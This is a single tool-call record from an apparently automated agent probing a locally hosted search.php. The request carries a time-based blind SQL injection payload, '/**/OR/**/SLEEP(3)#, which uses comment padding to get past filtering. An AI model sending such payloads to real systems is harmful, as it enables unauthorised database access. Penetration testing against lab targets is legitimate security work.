# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试OR+SLEEP时间盲注绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check if SLEEP(3) causes delay with OR bypass","directly_call_identifier":"sqli_time_based_or_sleep","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/OR/**/SLEEP(3)#","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"测试OR+SLEEP时间盲注绕过","next_movements":[{"id":"sqli_hash_comment_test","op":"done"},{"id":"sqli_test_false_condition","op":"done"},{"content":"时间盲注测试: username='/**/OR/**/SLEEP(3)# 检查是否触发3秒延迟","id":"sqli_time_based_or_sleep","op":"add"}]}
```

